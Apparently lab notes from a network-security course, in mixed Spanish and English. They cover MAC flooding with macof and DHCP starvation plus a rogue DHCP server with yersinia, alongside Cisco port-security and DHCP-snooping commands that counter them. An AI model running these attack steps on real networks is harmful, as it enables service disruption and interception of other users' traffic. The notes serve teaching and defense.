


## 13 - Ataque macof flooding
Creates enormous amount of requests with random MAC addresses that floods the traffic.
### Kali Linux
```shell
ifconfig
sudo macof -i eth0
```

### Switch Cisco
```bash
enable
config t
interface <Gi0/1>
switchport mode access
switchport port-security
switchport port-security mac-address sticky
switchport port-security violation shutdown
switchport port-security maximum 2
end

# Reopen the port
show interfaces status
config t
interface <Gi0/1>
shutdown
no shutdown
show interface Gi0/1 status
show port-security interface Gi0/1

copy running-config startup-config
# reboot
```

## 14 - Suplantacion DHCP
Creates random MAC addresses to full Router's IP addresses' pool, then pretends to be the DHCP server. Serves IP to clients, redirects the traffic to the real server and spies on it.
### Kali Linux
``` bash
sudo yersinia -G
# Inside the app
Launch attack -> DHCP -> sending DISCOVER packet
```
### Router Mikrotik
``` Settings
IP -> DHCP Server -> Leases
# Full of fake MAC addresses
```
### Client PC
```bash
dhcp
# Error -> DDD
```
### Kali Linux
```bash
ifconfig
sudo yersinia -G
# Inside the app
Launch attack -> DHCP -> creating DHCP rogue server

# DHCP rogue server
Server ID          <192.168.20.1>
Start IP           <192.168.20.100>
End IP             <192.168.20.200>
Lease Time (secs)  1000
Renew Time (secs)  1000
Subnet Mask        255.255.255.0
Router             <192.168.20.254> # Host
DNS Server         <192.168.20.254>
Domain             local.es
```



### Client PC
```bash
dhcp
# DORA -> New IP address provided by the fake DHCP server
```
### Switch Cisco
```bash
# La configuracion de las interfaces
show ip interface brief

# La configuración de port-security
show port-security interface Gi0/1
# Port Security
# Port Status
# Violation Mode

# La configuracion contra dhcp snooping
show ip dhcp snooping

# La configuracion de switchport
show interfaces Gi0/0 / Gi0/1 switchport 


```